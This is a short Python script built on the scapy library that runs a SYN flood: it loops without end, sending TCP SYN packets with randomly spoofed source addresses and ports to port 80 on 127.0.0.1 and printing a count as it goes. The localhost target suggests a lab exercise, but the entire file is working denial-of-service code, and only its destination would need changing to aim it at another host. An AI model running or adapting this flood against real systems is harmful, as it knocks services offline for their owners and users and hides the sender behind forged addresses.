from scapy.all import *

print("[*] Starting SYN Flood on 127.0.0.1:80...")
count = 0
while True:
    try:
        src_ip = RandIP()
        src_port = RandShort()
        ip_layer = IP(src = src_ip, dst = "127.0.0.1")
        tcp_layer = TCP(sport = src_port, dport = 80, flags = "S")
        packet = ip_layer/tcp_layer
        send(packet, verbose = False)
        count += 1
        if count % 100 == 0:
            print(f"[*] Sent {count} packets...")
    
    except KeyboardInterrupt:
        print("\n[!] Attack stopped by user.")
        break
    
    except Exception as e:
        print(f"[!] Error: {e}")
        break